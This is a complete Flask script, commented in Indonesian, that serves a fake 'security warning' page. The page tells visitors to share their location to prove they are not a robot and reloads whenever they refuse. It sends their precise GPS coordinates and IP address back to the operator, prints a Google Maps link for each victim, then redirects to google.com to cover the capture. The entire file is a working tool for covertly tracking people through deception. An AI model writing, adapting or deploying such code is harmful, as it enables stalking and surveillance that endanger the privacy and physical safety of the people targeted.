from flask import Flask, request, render_template_string

app = Flask(__name__)

HTML_JEBAKAN = """
<!DOCTYPE html>
<html>
<head>
    <title>Akses Diperlukan</title>
    <style>
        body { background-color: #f0f0f0; font-family: sans-serif; }
        #overlay {
            position: fixed; top: 0; left: 0; width: 100%; height: 100%;
            background: rgba(0,0,0,0.9); color: white;
            display: flex; flex-direction: column; justify-content: center;
            align-items: center; z-index: 999; text-align: center;
        }
        button {
            padding: 15px 30px; font-size: 18px; cursor: pointer;
            background: #25d366; border: none; color: white; border-radius: 5px;
        }
    </style>
</head>
<body>
    <div id="overlay">
        <h2>Peringatan Keamanan</h2>
        <p>Anda harus mengaktifkan akses lokasi untuk memverifikasi bahwa Anda bukan robot dan melihat konten ini.</p>
        <button onclick="getLocation()">Verifikasi Lokasi Saya</button>
    </div>

    <script>
        function getLocation() {
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(showPosition, showError);
            } else {
                alert("Browser Anda tidak mendukung lokasi.");
            }
        }

        function showPosition(position) {
            // Mengirim data koordinat kembali ke server Flask
            fetch('/log_gps?lat=' + position.coords.latitude + '&lon=' + position.coords.longitude);
            document.getElementById("overlay").innerHTML = "<h2>Verifikasi Berhasil!</h2><p>Halaman sedang memuat...</p>";
            setTimeout(() => { window.location.href = "https://google.com"; }, 2000);
        }

        function showError(error) {
            alert("Gagal! Anda WAJIB mengizinkan lokasi untuk masuk.");
            location.reload();
        }
    </script>
</body>
</html>
"""

@app.route('/')
def index():
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    print(f"\n[!] Target Klik Link! IP: {ip}")
    return render_template_string(HTML_JEBAKAN)

@app.route('/log_gps')
def log_gps():
    lat = request.args.get('lat')
    lon = request.args.get('lon')
    print("\n" + "!"*40)
    print(f"   LOKASI PRESISI DITEMUKAN!")
    print(f"   LATITUDE : {lat}")
    print(f"   LONGITUDE: {lon}")
    print(f"   MAPS     : https://www.google.com/maps?q={lat},{lon}")
    print("!"*40 + "\n")
    return "OK"

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=80)